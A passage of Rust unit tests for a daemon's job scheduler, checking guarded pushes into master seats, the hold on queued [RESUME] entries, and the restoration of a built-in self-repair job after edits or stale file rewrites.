        crate::agent_write::set_test_sync_settle(true);
        done(&s);
    }
}

/// ★(0.14.56 · P1 D9 pre-CR · design r3 §5-7, §12 T-W4) W-8: the schedule push into a master/CEO seat gets the claim check.
#[cfg(test)]
mod d9_writer_guard_tests {
    use super::tests::test_daemon;
    use super::*;
    use crate::agent_queue_tests::{d9_received, d9_role_recorder, d9_with_write_ahead, wait_until};

    /// T-W4 / W-8: a write lands between the push's hand-off and its claim -> the claim refuses, 0 bytes of the push, and the
    /// push settles through its own zero-byte path (`schedule.push_refused`, reason `guard_aborted`; no job -> not diverted).
    /// With no foreign write the push's bytes are the pin's exactly. Mutant: the push keeps `guard: None`.
    #[test]
    #[cfg_attr(not(unix), ignore = "좌석 명령이 POSIX 셸 문법")]
    fn d9_pre_cr_t_w4_schedule_push_refused_at_claim_writes_nothing() {
        crate::delivery::tests::isolate_state_dir_for_thread("d9-tw4-sched");
        let daemon = test_daemon();
        let dir = daemon.socket_path.parent().expect("daemon dir").to_path_buf();
        let (s, out) = d9_role_recorder(&daemon, &dir, "tw4-sched", "master");
        let h = d9_with_write_ahead(&s, || inject_on(&daemon, &s, "[wakeup] tw4", None, crate::governance::D9WriterGuard::for_target(&daemon, &s)).expect("handed off"));
        wait_until("the push settled", || h.outcome.lock().unwrap().is_some());
        assert_eq!(d9_received(&out, 1), b"T".to_vec(), "0 bytes of the push - only the write ahead");
        let got = h.outcome.lock().unwrap().clone();
        assert!(matches!(&got, Some(PushOutcome::Refused(r)) if r.starts_with("guard_aborted")), "{got:?}");
        let refused: Vec<_> = daemon.bus.tail(400).into_iter().filter(|e| e["name"] == "schedule.push_refused").collect();
        assert_eq!(refused.len(), 1, "{refused:?}");
        assert_eq!(refused[0]["payload"]["reason"], serde_json::json!("guard_aborted"), "{refused:?}");
        // No foreign write: the pin's bytes, written and submitted.
        let h2 = inject_on(&daemon, &s, "[wakeup] tw4b", None, crate::governance::D9WriterGuard::for_target(&daemon, &s)).expect("handed off");
        wait_until("the second push settled", || h2.outcome.lock().unwrap().is_some());
        let mut want = b"T".to_vec();
        want.extend(crate::agent_write::Plan::paste("[wakeup] tw4b").with_submit(500, 0).planned_bytes());
        let got_bytes = d9_received(&out, want.len());
        let _ = s.child.lock().unwrap().kill();
        assert_eq!(got_bytes, want, "the pin's bytes after the refused push");
        assert_eq!(h2.outcome.lock().unwrap().clone(), Some(PushOutcome::Written));
    }

    #[test]
    #[cfg_attr(not(unix), ignore = "좌석 명령이 POSIX 셸 문법")]
    fn d9_bound_i2_schedule_diversion_delivers_at_first_idle_queue_pass() {
        let f = crate::agent_queue_tests::fx("i2-w8");
        let daemon = &f.daemon;
        let (s, out) = d9_role_recorder(daemon, &f.dir, "i2-w8", "master");
        let job: Job = serde_json::from_value(json!({"id":"i2-w8", "action":"push", "to":"master", "every_minutes":60})).unwrap();
        let h = d9_with_write_ahead(&s, || inject_on(daemon, &s, "i2-w8", Some(PushOrigin { job, role: Some(("master".into(), false)) }), crate::governance::D9WriterGuard::for_target(daemon, &s)).unwrap());
        wait_until("push settled", || h.outcome.lock().unwrap().is_some());
        assert_eq!(*h.outcome.lock().unwrap(), Some(PushOutcome::Diverted));
        let held = crate::agent_queue_tests::hold_writer(&s);
        let before = crate::governance::h_ledger_count(daemon, "queue");
        crate::governance::deliver_head_locked(daemon, &s, true, false, None, None, None, None, None);
        assert_eq!(crate::governance::h_ledger_count(daemon, "queue"), before, "S-W8: diverted queue item holds before pre-record");
        held.send(()).unwrap();
        wait_until("idle", || s.write_tx.gate().pending() == 0);
        assert!(crate::governance::deliver_head_locked(daemon, &s, true, false, None, None, None, None, None).is_some(), "S-W8: first idle pass delivers");
        wait_until("queue empty", || s.pending_queue.lock().unwrap().is_empty());
        let bytes = d9_received(&out, 2);
        assert_eq!(bytes.iter().filter(|&&b| b == b'\r').count(), 1, "S-W8: exactly one Return");
        let refused: Vec<_> = daemon.bus.tail(400).into_iter().filter(|e| e["name"] == "schedule.push_refused").collect();
        assert_eq!(refused.len(), 1);
        assert_eq!(refused[0]["payload"]["diverted"], json!(true));
    }

    /// T-S0 / W-8 (D3-BOUND r2 §1.5): S0 taken where `deliver_push_with` takes it (before its judgment - pinned in governance
    /// h7), then a foreign write admitted after the push's ledger pre-record and FINISHED before its hand-off -> the claim
    /// refuses: 0 bytes of the push, outcome `guard_aborted`.
    #[test]
    #[cfg_attr(not(unix), ignore = "좌석 명령이 POSIX 셸 문법")]
    fn d9_bound_t_s0_schedule_push_refused_after_a_write_finished_inside_the_window() {
        crate::delivery::tests::isolate_state_dir_for_thread("d9-ts0-sched");
        let daemon = test_daemon();
        let dir = daemon.socket_path.parent().expect("daemon dir").to_path_buf();
        let (s, out) = d9_role_recorder(&daemon, &dir, "ts0-sched", "master");
        let d9 = crate::governance::D9WriterGuard::for_target(&daemon, &s);
        crate::agent_queue_tests::d9_s0_foreign_write_after_pre_record(&s, b"F");
        let h = inject_on(&daemon, &s, "[wakeup] ts0", None, d9).expect("handed off");
        wait_until("the push settled", || h.outcome.lock().unwrap().is_some());
        let _ = s.child.lock().unwrap().kill();
        assert_eq!(d9_received(&out, 1), b"F".to_vec(), "0 bytes of the push - only the foreign write");
        let got = h.outcome.lock().unwrap().clone();
        assert!(matches!(&got, Some(PushOutcome::Refused(r)) if r.starts_with("guard_aborted")), "{got:?}");
    }

    /// T-W4 scope control: the same write ahead on a schedule push into a role-less agent seat (outside D9 scope) - no guard,
    /// as at the pin: the push is written after the foreign write. Mutant: guard every target.
    #[test]
    #[cfg_attr(not(unix), ignore = "좌석 명령이 POSIX 셸 문법")]
    fn d9_pre_cr_t_w4c_outside_d9_scope_the_push_has_no_guard() {
        crate::delivery::tests::isolate_state_dir_for_thread("d9-tw4c-sched");
        let daemon = test_daemon();
        let dir = daemon.socket_path.parent().expect("daemon dir").to_path_buf();
        let (s, out) = d9_role_recorder(&daemon, &dir, "tw4c-sched", "master");
        daemon.roles.lock().unwrap().remove("master");
        assert!(!crate::governance::d9_scope(&daemon, &s, false), "premise: outside D9 scope");
        let h = d9_with_write_ahead(&s, || inject_on(&daemon, &s, "[wakeup] tw4c", None, crate::governance::D9WriterGuard::for_target(&daemon, &s)).expect("handed off"));
        let mut want = b"T".to_vec();
        want.extend(crate::agent_write::Plan::paste("[wakeup] tw4c").with_submit(500, 0).planned_bytes());
        let got = d9_received(&out, want.len());
        wait_until("the push settled", || h.outcome.lock().unwrap().is_some());
        let _ = s.child.lock().unwrap().kill();
        assert_eq!(got, want, "the pin: written after the foreign write");
        assert_eq!(h.outcome.lock().unwrap().clone(), Some(PushOutcome::Written));
    }
}

/// ★(0.14.56 · PKG1-M1 · DESIGN-ADDENDUM-PKG1-M1.md sec 5; head ruling HEAD-RULING-PKG1-R1.md sec 2) After a master/CEO cycle the
/// converted authoritative job ([RESUME]) is the FIRST machine input: a schedule push issued between quiesce-off and the queue tick
/// waits behind it and is still delivered without a human (S1, S6). The hold is bounded: once the oldest authoritative entry has
/// waited the quiesce hold (600 s), pushes take their old path and ONE `queue.authoritative_hold_lapsed` names it (S5 - the jam case,
/// S5b). The age is the daemon's monotonic insertion age, not the wall clock (S7).
#[cfg(test)]
mod pkg1_auth_hold_tests {
    use super::*;
    use crate::agent_queue_tests::{
        d9_received, d9_role_recorder, fx, pkg1_at, pkg1_authoritative_job, pkg1_drain, pkg1_lapse_events, pkg1_raw_authoritative,
    };

    fn push_job(id: &str) -> Job {
        serde_json::from_value(json!({"id": id, "action": "push", "to": "master", "every_minutes": 60})).unwrap()
    }

    fn quiescing(s: &crate::state::Surface) {
        *s.agent_status.lock().unwrap() = Some(crate::state::AgentStatus {
            state: "quiescing".into(),
            context_pct: None,
            task: None,
            updated_at: now_epoch(),
        });
    }

    /// S1 (the reviewer's specimen) + S6 (queue pair): quiesce on -> the step-7 reinject is converted into one authoritative job ->
    /// quiesce off -> a schedule push BEFORE the tick -> the tick. The [RESUME] bytes precede the push bytes; no runaway (one job for
    /// the inject, one queue item for the held push, one Return each); no block (the held push is delivered by the next tick, no
    /// human key, the queue ends empty). RED (77f66491): the push is typed directly, ahead of the [RESUME].
    #[test]
    #[cfg_attr(not(unix), ignore = "좌석 명령이 POSIX 셸 문법")]
    fn pkg1_s1_schedule_push_after_quiesce_off_waits_behind_the_resume() {
        let f = fx("pkg1-s1");
        let daemon = &f.daemon;
        let (s, out) = d9_role_recorder(daemon, &f.dir, "pkg1-s1", "master");
        quiescing(&s);
        let resume = pkg1_authoritative_job(daemon, &s, "[RESUME] pkg1-s1");
        assert!(crate::governance::release_quiescing(daemon, &s, "pkg1-test"), "premise: quiescing was on");
        assert_eq!(s.pending_queue.lock().unwrap().len(), 1, "no runaway: one queue job for one inject");
        let how = deliver_push(daemon, &push_job("pkg1-s1"), s.id, "[wakeup] pkg1-s1", None);
        assert_eq!(how, Ok("queued(gate:authoritative)"), "the push must wait behind the queued [RESUME]");
        let ids: Vec<String> = s.pending_queue.lock().unwrap().iter().map(|e| e.id.clone()).collect();
        assert_eq!(ids.len(), 2, "no runaway: exactly one queue item for the held push: {ids:?}");
        assert_eq!(ids[0], resume, "the [RESUME] stays the head");
        pkg1_drain(daemon, &s, 4);
        let story = crate::agent_queue_tests::pkg1_queue_story(daemon, &s);
        assert!(s.pending_queue.lock().unwrap().is_empty(), "no block: the held push was delivered without a human: {story}");
        let bytes = d9_received(&out, 2);
        let _ = s.child.lock().unwrap().kill();
        let (r, p) = (pkg1_at(&bytes, "[RESUME] pkg1-s1"), pkg1_at(&bytes, "[wakeup] pkg1-s1"));
        assert!(r.is_some() && p.is_some(), "both bodies reached the receiver: {}", String::from_utf8_lossy(&bytes));
        assert!(r < p, "the [RESUME] must be the first machine input: {}", String::from_utf8_lossy(&bytes));
        assert_eq!(bytes.iter().filter(|&&b| b == b'\r').count(), 2, "one Return per body, no retry");
    }

    /// S5 + the jam case (head check condition 2): the authoritative entry cannot be delivered (no tick ever writes it) and its age
    /// is past the bound (a WAL-restored entry: wall-clock age 700 s >= 600 s). Pushes take their old path (written directly) and
    /// exactly ONE lapse event names the entry, with `clock: wall`. RED (77f66491): no lapse event.
    #[test]
    #[cfg_attr(not(unix), ignore = "좌석 명령이 POSIX 셸 문법")]
    fn pkg1_s5_jammed_job_lapses_after_the_bound_with_one_event() {
        let f = fx("pkg1-s5");
        let daemon = &f.daemon;
        let (s, out) = d9_role_recorder(daemon, &f.dir, "pkg1-s5", "master");
        let jammed = pkg1_raw_authoritative(daemon, &s, "[RESUME] pkg1-s5", 700.0);
        assert_eq!(deliver_push(daemon, &push_job("pkg1-s5a"), s.id, "[wakeup] pkg1-s5a", None), Ok("pushed"));
        assert_eq!(deliver_push(daemon, &push_job("pkg1-s5b"), s.id, "[wakeup] pkg1-s5b", None), Ok("pushed"));
        let bytes = d9_received(&out, 2);
        let queued = s.pending_queue.lock().unwrap().len(); // read before the kill: a seat exit disposes its queue
        let story = crate::agent_queue_tests::pkg1_queue_story(daemon, &s);
        let _ = s.child.lock().unwrap().kill();
        assert!(pkg1_at(&bytes, "[wakeup] pkg1-s5b").is_some(), "the producers resumed by their old path");
        let ev = pkg1_lapse_events(daemon, s.id);
        assert_eq!(ev.len(), 1, "exactly one lapse event per entry: {ev:?}");
        assert_eq!(ev[0]["payload"]["queue_entry_id"], json!(jammed), "{ev:?}");
        assert_eq!(ev[0]["payload"]["clock"], json!("wall"), "a restored entry has no monotonic record: {ev:?}");
        assert_eq!(queued, 1, "the jammed job is not dropped by the lapse: {story}");
    }

    /// S5b: the OLDEST authoritative entry governs - a jammed old job (wall age 700 s) with a fresh step-7 job behind it still
    /// lapses, so repeated cycles cannot extend the hold forever. RED (77f66491): no lapse event.
    #[test]
    #[cfg_attr(not(unix), ignore = "좌석 명령이 POSIX 셸 문법")]
    fn pkg1_s5b_the_oldest_authoritative_entry_governs_the_bound() {
        let f = fx("pkg1-s5b");
        let daemon = &f.daemon;
        let (s, _out) = d9_role_recorder(daemon, &f.dir, "pkg1-s5b", "master");
        let old = pkg1_raw_authoritative(daemon, &s, "[RESUME] pkg1-s5b old", 700.0);
        let _fresh = pkg1_authoritative_job(daemon, &s, "[RESUME] pkg1-s5b fresh");
        assert_eq!(deliver_push(daemon, &push_job("pkg1-s5b"), s.id, "[wakeup] pkg1-s5b", None), Ok("pushed"));
        let _ = s.child.lock().unwrap().kill();
        let ev = pkg1_lapse_events(daemon, s.id);
        assert_eq!(ev.len(), 1, "{ev:?}");
        assert_eq!(ev[0]["payload"]["queue_entry_id"], json!(old), "the oldest entry is the one that lapsed: {ev:?}");
    }

    /// S7: the hold's age is the daemon's MONOTONIC insertion age. A step-7 job whose wall-clock `enqueued_at` reads 5,000 s old
    /// (a sleep or a clock jump) but which was inserted a moment ago still holds the push, and no lapse event fires.
    /// RED (77f66491): the push is typed directly.
    #[test]
    #[cfg_attr(not(unix), ignore = "좌석 명령이 POSIX 셸 문법")]
    fn pkg1_s7_the_monotonic_insertion_age_governs_not_the_wall_clock() {
        let f = fx("pkg1-s7");
        let daemon = &f.daemon;
        let (s, _out) = d9_role_recorder(daemon, &f.dir, "pkg1-s7", "master");
        let id = pkg1_authoritative_job(daemon, &s, "[RESUME] pkg1-s7");
        for e in s.pending_queue.lock().unwrap().iter_mut().filter(|e| e.id == id) {
            e.enqueued_at -= 5000.0;
        }
        assert_eq!(deliver_push(daemon, &push_job("pkg1-s7"), s.id, "[wakeup] pkg1-s7", None), Ok("queued(gate:authoritative)"));
        let _ = s.child.lock().unwrap().kill();
        assert!(pkg1_lapse_events(daemon, s.id).is_empty(), "a wall-clock jump must not lapse the hold");
    }
}

#[cfg(test)]
#[path = "schedule_integrity_tests.rs"]
mod integrity_tests;

#[cfg(test)]
#[path = "schedule_lock_policy_tests.rs"]
mod lock_policy_tests;

/// ★0.15.0 (T6 · contract C7) — the ONE appended built-in job: its definition, its ensure rule (RULINGS
/// AW7 as amended by AY7) and the proof that every pre-existing built-in stays as at v0.14.56.
#[cfg(test)]
mod repair_job_schedule_tests {
    use super::*;

    fn def() -> serde_json::Value {
        builtin_jobs()
            .into_iter()
            .find(|j| j["id"].as_str() == Some(REPAIR_JOB_ID))
            .expect("the appended job")
    }

    /// O-C7-1 / O-C7-2 / 7.6 / X1: id, marker, version (no bump), every 2 minutes, COMMAND mode
    /// (never the master's input — appendix A 1-9), no `to` / `via_queue` / `base_only` / text, the
    /// command the contract fixes; it passes the scheduler's own `Job` deserialisation.
    #[test]
    fn appended_job_is_command_mode_no_queue() {
        let j = def();
        assert_eq!(j["_builtin"], "repair");
        assert_eq!(j["_builtin_version"].as_u64(), Some(BUILTIN_JOBS_VERSION));
        assert_eq!(BUILTIN_JOBS_VERSION, 2, "no bump for an appended id");
        assert_eq!(j["every_minutes"].as_u64(), Some(2));
        assert_eq!(j["action"], "command");
        assert_eq!(j["command"], "CYS_NO_AUTOSTART=1 cys repair tick");
        for absent in ["to", "via_queue", "base_only", "text", "text_command", "if_absent", "at"] {
            assert!(j.get(absent).is_none(), "{absent} must not be set");
        }
        let job: Job = serde_json::from_value(j.clone()).expect("Job deserialisation");
        assert_eq!(job.id, REPAIR_JOB_ID);
        assert_eq!(builtin_jobs().iter().filter(|b| b["id"].as_str() == Some(REPAIR_JOB_ID)).count(), 1, "exactly ONE appended job");
        assert_eq!(builtin_jobs().last().and_then(|b| b["id"].as_str()), Some(REPAIR_JOB_ID), "appended at the end");
    }

    /// The nine pre-existing definitions are byte-identical to v0.14.56: the source text of
    /// `builtin_jobs()` up to the appended block hashes to the tag's text (verified against
    /// `git show v0.14.56:src/bin/cysd/schedule.rs` when this pin was written).
    #[test]
    fn appended_job_does_not_change_other_builtins_source() {
        let src = include_str!("schedule.rs");
        let a = src.find("fn builtin_jobs() -> Vec<serde_json::Value> {").unwrap();
        let b = a + src[a..].find("        // ── ★0.15.0 「스스로 해결」(T6").unwrap();
        use sha2::{Digest, Sha256};
        let h: String = Sha256::digest(src[a..b].as_bytes()).iter().map(|x| format!("{x:02x}")).collect();
        assert_eq!(h, "2ee0b15ea96bfabfcd7922b65f33990c1adde6ffd924cd34ac2f02f1ee1a9924");
    }

    /// AW7 / AY7: a stored `repair-probation-tick` that was edited, stripped of its marker or deleted
    /// gets back its ENTIRE code definition — and NOTHING else moves: the user's job, a built-in whose
    /// action the operator edited, a built-in whose command the operator edited, every other entry
    /// stay byte-identical (removing or breaking the appended job leaves every pre-existing job as at
    /// v0.14.56). The rule of the other built-ins is unchanged (a user job holding THEIR id is kept).
    #[test]
    fn appended_job_restored_whole_others_untouched() {
        let mut jobs: Vec<serde_json::Value> = vec![json!({"id": "user-custom-job", "every_minutes": 30, "action": "push", "to": "master"})];
        apply_builtin_jobs(&mut jobs);
        // operator edits of other built-ins, and a user job holding a built-in id without the marker
        for j in jobs.iter_mut() {
            if j["id"] == "cycle-autopilot-tick" {
                j["command"] = json!("echo operator-edited");
            }
            if j["id"] == "cso-alert-inbox-check-60m" {
                j["action"] = json!("command");
            }
        }
        jobs.retain(|j| j["id"] != "fleet-digest");
        jobs.push(json!({"id": "fleet-digest", "every_minutes": 5, "action": "push", "to": "master", "text": "mine"}));
        let others_before: Vec<serde_json::Value> = jobs.iter().filter(|j| j["id"] != REPAIR_JOB_ID).cloned().collect();
        for breakage in ["edited", "unmarked", "deleted"] {
            let mut js = jobs.clone();
            match breakage {
                "edited" => {
                    for j in js.iter_mut().filter(|j| j["id"] == REPAIR_JOB_ID) {
                        j["every_minutes"] = json!(99999);
                        j["command"] = json!("true");
                    }
                }
                "unmarked" => {
                    for j in js.iter_mut().filter(|j| j["id"] == REPAIR_JOB_ID) {
                        j.as_object_mut().unwrap().remove("_builtin");
                    }
                }
                _ => js.retain(|j| j["id"] != REPAIR_JOB_ID),
            }
            let (changed, conflicts, _) = apply_builtin_jobs(&mut js);
            assert!(changed, "{breakage}: restored");
            assert!(!conflicts.contains(&REPAIR_JOB_ID.to_string()), "{breakage}: never a preemption");
            assert_eq!(js.iter().find(|j| j["id"] == REPAIR_JOB_ID).unwrap(), &def(), "{breakage}: the whole definition");
            let others: Vec<serde_json::Value> = js.iter().filter(|j| j["id"] != REPAIR_JOB_ID).cloned().collect();
            assert_eq!(others, others_before, "{breakage}: another job moved");
        }
        // a second ensure changes nothing (idempotent)
        let mut js = jobs.clone();
        let (changed, _, _) = apply_builtin_jobs(&mut js);
        assert!(!changed);
    }

    /// CU4: a duplicate entry under the job's id (one edited, one intact) is restored ONCE and the
    /// duplicates are dropped; every other job stays byte-identical.
    #[test]
    fn duplicate_entries_of_the_job_are_restored_once() {
        let mut jobs: Vec<serde_json::Value> = Vec::new();
        apply_builtin_jobs(&mut jobs);
        let def = jobs.iter().find(|j| j["id"] == REPAIR_JOB_ID).unwrap().clone();
        let mut broken = def.clone();
        broken["every_minutes"] = json!(99999);
        jobs.push(broken);
        jobs.push(def.clone());
        let others_before: Vec<serde_json::Value> = jobs.iter().filter(|j| j["id"] != REPAIR_JOB_ID).cloned().collect();
        let (changed, _, _) = apply_builtin_jobs(&mut jobs);
        assert!(changed);
        let mine: Vec<&serde_json::Value> = jobs.iter().filter(|j| j["id"] == REPAIR_JOB_ID).collect();
        assert_eq!(mine.len(), 1, "one entry");
        assert_eq!(mine[0], &def, "the whole definition");
        let others: Vec<serde_json::Value> = jobs.iter().filter(|j| j["id"] != REPAIR_JOB_ID).cloned().collect();
        assert_eq!(others, others_before);
    }

    /// I-F3-12 (s4) + (s5) — RULINGS AY7 "the ENTIRE definition": the stored job's `base_only` flag set (either value)
    /// or ANOTHER field of its definition changed (the version mark, an added `to` / `via_queue` / `text`) — the
    /// variants `appended_job_restored_whole_others_untouched` does not exercise. Each comes back as the whole code
    /// definition at the next ensure, so an ensure that restores only the marker / action / interval (AW7 as first
    /// written — the test plan's own mutation) is red here. Nothing else moves; a second ensure changes nothing.
    #[test]
    fn appended_job_restored_whole_when_base_only_or_another_field_changed() {
        let mut jobs: Vec<serde_json::Value> = vec![json!({"id": "user-custom-job", "every_minutes": 30, "action": "push", "to": "master"})];
        apply_builtin_jobs(&mut jobs);
        let others_before: Vec<serde_json::Value> = jobs.iter().filter(|j| j["id"] != REPAIR_JOB_ID).cloned().collect();
        let variants: [(&str, fn(&mut serde_json::Value)); 6] = [
            ("(s4) base_only set true", |j| j["base_only"] = json!(true)),
            ("(s4) base_only set false", |j| j["base_only"] = json!(false)),
            ("(s5) _builtin_version changed", |j| j["_builtin_version"] = json!(BUILTIN_JOBS_VERSION + 1)),
            ("(s5) via_queue added", |j| j["via_queue"] = json!(true)),
            ("(s5) to added", |j| j["to"] = json!("master")),
            ("(s5) text added", |j| j["text"] = json!("operator note")),
        ];
        for (variant, change) in variants {
            let mut js = jobs.clone();
            let entry = js.iter_mut().find(|j| j["id"] == REPAIR_JOB_ID).expect("the appended job");
            change(entry);
            assert_ne!(entry, &def(), "{variant}: the fixture changed nothing");
            let (changed, conflicts, _) = apply_builtin_jobs(&mut js);
            assert!(changed, "{variant}: restored");
            assert!(!conflicts.contains(&REPAIR_JOB_ID.to_string()), "{variant}: never a preemption");
            let mine: Vec<&serde_json::Value> = js.iter().filter(|j| j["id"] == REPAIR_JOB_ID).collect();
            assert_eq!(mine, vec![&def()], "{variant}: one entry, the whole definition");
            let others: Vec<serde_json::Value> = js.iter().filter(|j| j["id"] != REPAIR_JOB_ID).cloned().collect();
            assert_eq!(others, others_before, "{variant}: another job moved");
            let (again, _, _) = apply_builtin_jobs(&mut js);
            assert!(!again, "{variant}: a second ensure changes nothing");
        }
    }

    /// I-F4-19 (design §4-9 "예약기의 일반 시간 초과 동작은 바꾸지 않는다" · RULINGS HN3 · stage-5 map I: NONE): the
    /// scheduler's command deadline stays 600 s, report-only, on the ONE command execution path — `fire_command`, which
    /// every `action: "command"` job (the appended `repair-probation-tick` too) goes through. Pinned without waiting:
    /// a source pin of the call site and its value, in the form of `job_result_ledger_is_memory_only_and_never_gates_firing`
    /// (the fn body is cut out of the production text, so this test's own needles cannot satisfy it).
    #[test]
    fn command_deadline_stays_600s_on_the_one_command_path() {
        let src = include_str!("schedule.rs");
        let at = src.find("\nasync fn fire_command(daemon: &Arc<Daemon>, job: &Job) -> Result<String, String> {").expect("fire_command 소실");
        let end = at + 1 + src[at + 1..].find("\n}\n").expect("fire_command 끝");
        let body = &src[at..end];
        assert_eq!(body.matches("tokio::time::timeout(").count(), 1, "the command path has exactly one deadline");
        assert!(
            // S.06: `output` was `c.output()`; it is the same wait, taken apart so that the end of the process is seen behind the deadline too
            body.contains("tokio::time::timeout(Duration::from_secs(600), output)"),
            "the scheduler's command deadline is no longer 600 s around the command's output"
        );
        assert!(body.contains(".map_err(|_| \"command timed out (600s)\".to_string())?"), "the deadline's report changed");
        assert_eq!(src.matches("\"command\" => fire_command(&daemon, &job).await,").count(), 1, "every command job reaches fire_command");
    }

    // ── WS1 (whole-diff F3-B2 · RULINGS JV3 → JX1 – JX3): the fixed self-repair job comes back at the scheduler's NEXT
    //    TICK after another writer removed it from a VALID file — through the tick's own loader
    //    (`load_jobs_hot_reload` → `load_jobs_at(path, LoadMode::HotReload)`, the first step of `scheduler_tick`; a
    //    unit test cannot run `scheduler_tick` itself — it fires real commands and reads the lane's own pack) — and
    //    nothing else comes back. ────────────────────────────────────────────────────────────────────────────────────

    fn ws1_dir(tag: &str) -> PathBuf {
        static SEQ: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);
        let n = SEQ.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
        let dir = std::env::temp_dir().join(format!("cys-ws1-{tag}-{}-{n}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        dir
    }
    fn ws1_doc(path: &std::path::Path) -> serde_json::Value {
        serde_json::from_slice(&std::fs::read(path).unwrap()).unwrap()
    }
    fn ws1_jobs(path: &std::path::Path) -> Vec<serde_json::Value> {
        ws1_doc(path)["jobs"].as_array().cloned().unwrap_or_default()
    }
    /// Another writer's whole-file replace (temp + rename — the preflight's `_write_json_lf_atomic`, the department seed).
    fn ws1_replace(path: &std::path::Path, doc: &serde_json::Value) {
        let tmp = path.with_file_name("schedule.json.ws1-writer.tmp");
        std::fs::write(&tmp, serde_json::to_string_pretty(doc).unwrap()).unwrap();
        std::fs::rename(&tmp, path).unwrap();
    }
    /// The file's identity, time and bytes: a write by the daemon (temp + rename) gives another inode.
    fn ws1_stamp(path: &std::path::Path) -> (u64, std::time::SystemTime, Vec<u8>) {
        let m = std::fs::metadata(path).unwrap();
        #[cfg(unix)]
        let ino = {
            use std::os::unix::fs::MetadataExt;
            m.ino()
        };
        #[cfg(not(unix))]
        let ino = 0;
        (ino, m.modified().unwrap(), std::fs::read(path).unwrap())
    }
    /// A released lane's schedule as v0.14.56's boot leaves it: a user's job and the nine released built-ins.
    fn ws1_released() -> Vec<serde_json::Value> {
        let mut jobs = vec![json!({"id": "user-custom-job", "every_minutes": 30, "action": "push", "to": "master", "text": "mine"})];
        apply_builtin_jobs(&mut jobs);
        jobs.retain(|j| j["id"] != REPAIR_JOB_ID);
        jobs
    }

    /// WS1 · RULINGS KN1 — "no writer may remove it" is the job's ID in the library's ONE definition
    /// (`cys::repair::probation::FIXED_BUILTIN_JOB_IDS`, beside `REPAIR_JOB_ID`); today exactly the repair job (a later
    /// safety job joins by its id there). Every fixed id has its definition in `builtin_jobs()`, the daemon's predicate
    /// selects exactly that set, and no definition carries a `_builtin_fixed` field (a field of the file decides nothing).
    /// (Before KN1: the set of definitions carrying `"_builtin_fixed": true` was asserted to be `[REPAIR_JOB_ID]`.)
    #[test]
    fn ws1_the_fixed_set_is_exactly_the_repair_job() {
        assert_eq!(cys::repair::probation::FIXED_BUILTIN_JOB_IDS, &[REPAIR_JOB_ID], "the library's fixed set");
        assert_eq!(REPAIR_JOB_ID, "repair-probation-tick");
        let defs = builtin_jobs();
        let by_predicate: Vec<&str> = defs.iter().filter(|j| is_fixed_builtin(j)).filter_map(|j| j["id"].as_str()).collect();
        assert_eq!(by_predicate, vec![REPAIR_JOB_ID], "the daemon's predicate selects the library's set, each with a definition");
        assert!(defs.iter().all(|j| j.get("_builtin_fixed").is_none()), "a definition carries a fixedness field again");
    }

    /// WS1 · RULINGS JV3 / JX1 — the whole-diff review's sequence (F3-B2): the preflight's C16 reads the schedule (no
    /// report job — it will fix), the new daemon's boot registers the repair job, the preflight writes its OLDER read
    /// back with its one job appended (a whole-file replace without the lock — released code, not changed). The job is
    /// gone from a VALID file, and before JX1 no tick put it back until a restart. The next tick restores it WHOLE under
    /// the lock it holds; the preflight's job, the user's job and every released built-in stay as they are, in their
    /// order; the file is written once — later ticks write nothing.
    #[test]
    fn ws1_a_repair_job_removed_by_a_stale_rewrite_is_back_at_the_next_tick() {
        let dir = ws1_dir("race");
        let path = dir.join("schedule.json");
        ws1_replace(&path, &json!({"jobs": ws1_released()}));
        // ① the preflight reads
        let stale = ws1_doc(&path);
        // ② the new daemon's boot registers the appended job
        ensure_builtin_jobs_at(&path);
        assert!(ws1_jobs(&path).iter().any(|j| j["id"] == REPAIR_JOB_ID), "the boot registered the job");
        // ③ the preflight writes its older read back with its one job (`c16_report_schedule`'s fix)
        let mut c16 = stale.clone();
        c16["jobs"].as_array_mut().unwrap().push(json!({
            "id": "owner-progress-gate-5min", "every_minutes": 5, "action": "command",
            "command": "python3 \"${CYS_PACK_DIR:-$HOME/.cys/pack}/bin/javis_report_gate.py\" run", "if_absent": "skip"
        }));
        ws1_replace(&path, &c16);
        assert!(!ws1_jobs(&path).iter().any(|j| j["id"] == REPAIR_JOB_ID), "precondition: the job is gone from a valid file");
        let before = ws1_stamp(&path);
        // ④ the next tick
        let run = load_jobs_at(&path, LoadMode::HotReload);
        assert_eq!(run.iter().filter(|j| j.id == REPAIR_JOB_ID).count(), 1, "the tick did not bring the repair job back");
        let after = ws1_jobs(&path);
        let mine: Vec<&serde_json::Value> = after.iter().filter(|j| j["id"] == REPAIR_JOB_ID).collect();
        assert_eq!(mine, vec![&def()], "back in the file with its whole definition, once");
        let others: Vec<serde_json::Value> = after.iter().filter(|j| j["id"] != REPAIR_JOB_ID).cloned().collect();
        assert_eq!(&others, c16["jobs"].as_array().unwrap(), "the preflight's job, the user's job, every released built-in: untouched, in order");
        let written = ws1_stamp(&path);
        assert_ne!(written.2, before.2, "the tick wrote the file");
        for tick in 2..=4 {
            let run = load_jobs_at(&path, LoadMode::HotReload);
            assert_eq!(run.iter().filter(|j| j.id == REPAIR_JOB_ID).count(), 1);
            assert!(ws1_stamp(&path) == written, "tick {tick} wrote again — the file is written once");
        }
        assert!(!ScheduleFileLock::lock_dir_for(&path).exists(), "the lock is released");
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// WS1 · RULINGS JX1 — a failed write is tried again at the next tick: the tick holds the lock but its write fails
    /// (the folder refuses new files during that one tick); the file stays as it was and nothing is left beside it; at
    /// the next tick the write succeeds and the job is back whole.
    #[cfg(unix)]
    #[test]
    fn ws1_a_failed_restore_write_is_tried_again_at_the_next_tick() {
        use std::os::unix::fs::PermissionsExt;
        let dir = ws1_dir("retry");
        let path = dir.join("schedule.json");
        ws1_replace(&path, &json!({"jobs": ws1_released()}));
        let before = std::fs::read(&path).unwrap();
        // the lock is taken as the tick takes it; then the folder refuses new files (the write's temp file)
        let refusing = |p: &std::path::Path| {
            let lock = ScheduleFileLock::acquire(p);
            std::fs::set_permissions(p.parent().unwrap(), std::fs::Permissions::from_mode(0o555)).unwrap();
            lock
        };
        let _ = load_jobs_at_access(&path, LoadMode::HotReload, &|p| std::fs::read(p), &refusing);
        std::fs::set_permissions(&dir, std::fs::Permissions::from_mode(0o755)).unwrap();
